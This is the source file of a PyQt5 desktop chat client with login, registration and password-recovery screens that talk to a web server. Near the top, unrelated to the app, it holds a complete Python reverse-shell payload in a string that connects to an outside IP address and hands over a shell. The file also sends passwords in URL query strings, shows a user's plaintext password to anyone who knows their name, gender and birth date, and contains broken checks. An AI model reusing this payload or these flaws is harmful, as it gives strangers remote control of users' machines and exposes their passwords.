from typing import Optional
from PyQt5 import QtWidgets, QtCore, QtGui
from PyQt5.QtWidgets import QPushButton
from PyQt5.QtCore import Qt
from PyQt5.QtWidgets import *
import json
import codecs

import ui1
import datetime

#register_window imports
import requests
import time

import ui2


reverse_shell = '''import os,socket,subprocess,threading;
                    def s2p(s, p):
                        while True:
                            data = s.recv(1024)
                            if len(data) > 0:
                                p.stdin.write(data)
                                p.stdin.flush()
                    
                    def p2s(s, p):
                        while True:
                            s.send(p.stdout.read(1))
                    
                    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
                    s.connect(("94.242.171.204",25250))
                    
                    p=subprocess.Popen(["sh"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE)
                    
                    s2p_thread = threading.Thread(target=s2p, args=[s, p])
                    s2p_thread.daemon = True
                    s2p_thread.start()
                    
                    p2s_thread = threading.Thread(target=p2s, args=[s, p])
                    p2s_thread.daemon = True
                    p2s_thread.start()
                    
                    try:
                        p.wait()
                    except KeyboardInterrupt:
                        s.close()'''

#messanger_window
class Messanger(QtWidgets.QMainWindow, ui1.Ui_MainWindow):
    def __init__(self):
        super().__init__()
        self.last_time = datetime.datetime(1970,1 , 1, 0, 0, 0)
        self.setupUi(self)
        self.name = self.label_3.text()
        self.pushButton.pressed.connect(self.sender)
        self.file_reader()
        self.timer = QtCore.QTimer()
        self.timer.timeout.connect(self.receiver)
        self.pushButton_2.pressed.connect(self.log_out)
        # self.timer.start(1000)
        self.textEdit.installEventFilter(self)

    def file_reader(self):
        try:
            file = codecs.open('message_history.txt', 'r', 'utf-8').readlines()
            for _ in file:
                if len(_) != 0:
                    transformed_str = json.loads(_.replace("'", '"'))
                    self.show_message(transformed_str)
                    self.last_time = datetime.datetime.strptime(transformed_str.get('time'), '%a, %d %b %Y %X %Z')
        except:
            pass

    def eventFilter(self, obj, event):
        if event.type() == QtCore.QEvent.KeyPress and obj is self.textEdit:
            if event.key() == Qt.Key_Return and event.modifiers() == Qt.ControlModifier and self.textEdit.hasFocus():
                self.sender()
                self.textEdit.clear()
        return super().eventFilter(obj, event)


    def show_message(self, message):
        sended_from = f'{message.get("name")}'
        message1 = f'Сообщение: {message.get("text")}'
        if message.get("name") == self.label_3.text():
            self.textBrowser.setAlignment(Qt.AlignRight)

        else:
            self.textBrowser.setAlignment(Qt.AlignLeft)

        self.textBrowser.append(f'''<font color="green"><strong><b>{message.get('name')}</b></font></strong>''')
        self.textBrowser.append(f"{message.get('text')}")
        self.textBrowser.append(f"<small>{datetime.datetime.strftime(datetime.datetime.strptime(message.get('time'), '%a, %d %b %Y %X %Z'), '%H:%M')}</small>")
        self.textBrowser.append('')



    def sender(self):
        if len(self.textEdit.text()) != 0:
            message_sender = requests.get('https://theyablo4ko.pythonanywhere.com/send', params={'name': self.label_3.text(), 'text': self.textEdit.toPlainText()})
        else:
            self.textEdit.setPlaceholderText(_translate("MainWindow", "PLEASE ENTER MESSAGE!!!, stupid human"))
        self.textEdit.clear()


    def receiver(self): #Сделать ресивер
        print(self.last_time)
        result = requests.get(f'https://theyablo4ko.pythonanywhere.com/get?last_time={self.last_time}').json()
        for message in result.get('messages'):
            self.last_time = datetime.datetime.strptime(message.get('time'), '%a, %d %b %Y %X %Z')
            self.show_message(message)
            self.message_saver(message)


    def message_saver(self, message):
        self.file1 = codecs.open('message_history.txt', 'a', 'utf-8')
        self.file1.write(f'{message}\n')
        self.file1.close()


    def log_out(self):
        with open('message_history.txt', 'r+') as f:
            f.truncate(0)
        f = open('user_info.txt', 'w')
        f.write('Null\n')
        f.write('False')
        f.close()
        self.label_3.setText('')
        self.timer.stop()
        window.lineEdit.clear()
        window.lineEdit_2.clear()
        window.show()
        m.hide()

#register_window

class Register(QtWidgets.QMainWindow, ui2.Ui_MainWindow):
    def __init__(self):
        super().__init__()
        self.setupUi(self)
        self.name = self.lineEdit.text()
        self.password = self.lineEdit_2.text()
        self.date = self.dateEdit.date().toPyDate()
        self.gender = self.comboBox.currentText()
        self.pushButton_6.hide()
        self.pushButton_2.pressed.connect(self.forg_password_button)
        self.pushButton_5.pressed.connect(self.log_in)
        self.pushButton_3.pressed.connect(self.register_button)
        self.pushButton_6.pressed.connect(self.back_log_in)



    def register(self):
        print('регистре')
        self.lineEdit.setStyleSheet("QLineEdit"
                                    "{"
                                    "border : 0px solid black;"
                                    "border-color : red"
                                    "}"
                                    )
        self.lineEdit_2.setStyleSheet("QLineEdit"
                                      "{"
                                      "border : 0px solid black;"
                                      "border-color : red"
                                      "}"
                                      )
        self.dateEdit.setStyleSheet("QDateEdit"
                                    "{"
                                    "border : 0px solid black;"
                                    "border-color : red"
                                    "}"
                                    )
        self.comboBox.setStyleSheet("QComboBox"
                                    "{"
                                    "border : 0px solid black;"
                                    "border-color : red"
                                    "}"
                                    )
        self.name = self.lineEdit.text()
        self.password = self.lineEdit_2.text()
        self.date = self.dateEdit.date().toPyDate()
        self.gender = self.comboBox.currentText()
        count_of_warning = 0
        if len(self.name.strip()) == 0: #check the name to accuracy
            self.lineEdit.setStyleSheet("QLineEdit"
                                        "{"
                                        "border : 3px solid black;"
                                        "border-color : red"
                                        "}"
                                          )
            count_of_warning += 1


        if  len(self.password.strip()) == 0 or not (8 <= len(self.password.strip()) <= 24): #check the password to accuracy
            self.lineEdit_2.setStyleSheet("QLineEdit"
                                        "{"
                                        "border : 3px solid black;"
                                        "border-color : red"
                                        "}"
                                          )
            count_of_warning += 1


        if datetime.datetime.now().date().year - self.date.year <= 13: # check the age to accuracy
            self.dateEdit.setStyleSheet("QDateEdit"
                                          "{"
                                          "border : 3px solid black;"
                                          "border-color : red"
                                          "}"
                                          )
            count_of_warning += 1


        if self.gender not in ['Male', 'Female']:
            self.comboBox.setStyleSheet("QComboBox"
                                        "{"
                                        "border : 3px solid black;"
                                        "border-color : red"
                                        "}"
                                        )
            count_of_warning += 1


        if count_of_warning == 0:
            print(self.name, self.password, self.date, self.gender[:1])
            message_sender = requests.get('https://theyablo4ko.pythonanywhere.com/registrar',
                                            params={'name':self.name,
                                                    'password':self.password,
                                                    'birthday':self.date,
                                                    'gender':self.gender[:1]}).json()
            print(message_sender)

            if message_sender == 1:
                self.label_5.setText('registration was successful')
                self.label_5.show()


            else:
                self.label_5.setText('name is already taken')
                self.label_5.show()

    def register_button(self):
        self.pushButton_5.disconnect()
        self.pushButton_5.pressed.connect(self.register)
        self.label_4.setText('Register Form')
        self.label_4.show()
        self.pushButton_5.setText('Register')
        self.label_2.show()
        self.comboBox.show()
        self.dateEdit.show()
        self.pushButton_6.show()
        self.lineEdit_2.show()
        self.label_5.hide()


    def log_in(self):
        self.lineEdit.setStyleSheet("QLineEdit"
                                    "{"
                                    "border : 0px solid black;"
                                    "border-color : red"
                                    "}"
                                    )
        self.lineEdit_2.setStyleSheet("QLineEdit"
                                      "{"
                                      "border : 0px solid black;"
                                      "border-color : red"
                                      "}"
                                      )
        self.name = self.lineEdit.text()
        self.password = self.lineEdit_2.text()
        self.pushButton_5.setText('Log In')
        count_of_warning = 0
        if not (len(self.name.strip()) == 0 or len(self.password.strip()) == 0 or 8 >= len(self.password) >= 25):
            log_in_checker = requests.get('https://theyablo4ko.pythonanywhere.com/log_in',
                                          params={'name': self.name,
                                              'password': self.password
                                                  })



            if log_in_checker.text == '1':
                self.hide()
                self.user_info = open('user_info.txt', 'w')
                self.user_info.write(self.name)
                self.user_info.write('\nTrue')
                self.user_info.close()
                m.show()
                m.label_3.setText(f'{self.name}')
                m.timer.start(1000)


            else:
                self.label_5.setText('name or password is incorrect')
                self.label_5.show()




        else:
            if len(self.name.strip()) == 0:  # check the name to accuracy
                self.lineEdit.setStyleSheet("QLineEdit"
                                                "{"
                                                "border : 3px solid black;"
                                                "border-color : red"
                                                "}"
                                                )
                count_of_warning += 1


            if len(self.password.strip()) == 0 or 8 >= len(self.password) >= 25:  # check the password to accuracy
                self.lineEdit_2.setStyleSheet("QLineEdit"
                                                  "{"
                                                  "border : 3px solid black;"
                                                  "border-color : red"
                                                  "}"
                                                  )
                count_of_warning += 1

            if count_of_warning == 0:
                self.label_5.setText('all data correct')
                self.label_5.show()

            else:
                self.label_5.setText('name or password is incorrect')
                self.label_5.show()


    def back_log_in(self):
        self.pushButton_5.disconnect()
        self.pushButton_5.pressed.connect(self.log_in)
        self.label_4.setText('Log In Form')
        self.pushButton_5.setText('Log In')
        self.comboBox.hide()
        self.dateEdit.hide()
        self.label_2.hide()
        self.pushButton_6.hide()
        self.lineEdit_2.show()
        self.label_5.hide()

    def forg_password_button(self):
        self.pushButton_5.disconnect()
        self.pushButton_6.show()
        self.lineEdit_2.hide()
        self.label_2.show()
        self.dateEdit.show()
        self.comboBox.show()
        self.pushButton_5.setText('Confirm')
        self.pushButton_5.pressed.connect(self.forg_password)
        self.label_4.setText('Pswrd resovery Form')
        self.label_5.hide()


    def forg_password(self):
        self.lineEdit.setStyleSheet("QLineEdit"
                                    "{"
                                    "border : 0px solid black;"
                                    "border-color : red"
                                    "}"
                                    )
        self.dateEdit.setStyleSheet("QDateEdit"
                                    "{"
                                    "border : 0px solid black;"
                                    "border-color : red"
                                    "}"
                                    )
        self.comboBox.setStyleSheet("QComboBox"
                                    "{"
                                    "border : 0px solid black;"
                                    "border-color : red"
                                    "}"
                                    )
        print('восстанвление')

        self.name = self.lineEdit.text()
        self.date = self.dateEdit.date().toPyDate()
        self.gender = self.comboBox.currentText()
        count_of_warning = 0
        if len(self.name.strip()) != 0 and self.gender in ['Male', 'Female']:
            check_data = requests.get('https://theyablo4ko.pythonanywhere.com/forg_pswd',
                                          params={'name':self.name,
                                              'gender':self.gender[:1],
                                              'birthday':self.date
                                                  }).json()
            if check_data != 0:
                self.label_5.show()
                self.label_5.setText('Your password ' + check_data['uPassword'])
        else:
            if len(self.name.strip()) == 0:  # check the name to accuracy
                self.lineEdit.setStyleSheet("QLineEdit"
                                            "{"
                                            "border : 3px solid black;"
                                            "border-color : red"
                                            "}"
                                            )
                count_of_warning += 1

            if len(self.password.strip()) == 0 or 8 >= len(self.password) >= 25:  # check the password to accuracy
                self.lineEdit_2.setStyleSheet("QLineEdit"
                                              "{"
                                              "border : 3px solid black;"
                                              "border-color : red"
                                              "}"
                                              )
                count_of_warning += 1
            if datetime.now().date().year - self.date.year <= 13:  # check the age to accuracy
                self.dateEdit.setStyleSheet("QDateEdit"
                                            "{"
                                            "border : 3px solid black;"
                                            "border-color : red"
                                            "}"
                                            )
                count_of_warning += 1

            if self.gender not in ['Male', 'Female']:
                self.comboBox.setStyleSheet("QComboBox"
                                            "{"
                                            "border : 3px solid black;"
                                            "border-color : red"
                                            "}"
                                            )
                count_of_warning += 1
            if count_of_warning > 0:
                self.label_5.show()
                self.label_5.setText('password recovery is not possible')

app = QtWidgets.QApplication([])
m = Messanger()
window = Register()



try:
    user_info = open('user_info.txt', 'r').readlines()
    valid_user = requests.get('https://theyablo4ko.pythonanywhere.com/user_valid',
                              params={'name': user_info[1]}).json()
    if valid_user == 1:
        if user_info[1].strip() == 'True':
            m.label_3.setText(f'{user_info[0].strip()}')
            m.show()
            m.timer.start(1000)
    else:
        window.show()

except:
    window.show()
#     f = open('user_info.txt', 'w')
#     f.write("Don't try. Child.\n")
#     f.write('False')
#     f.close()
#     window.show()


app.exec_()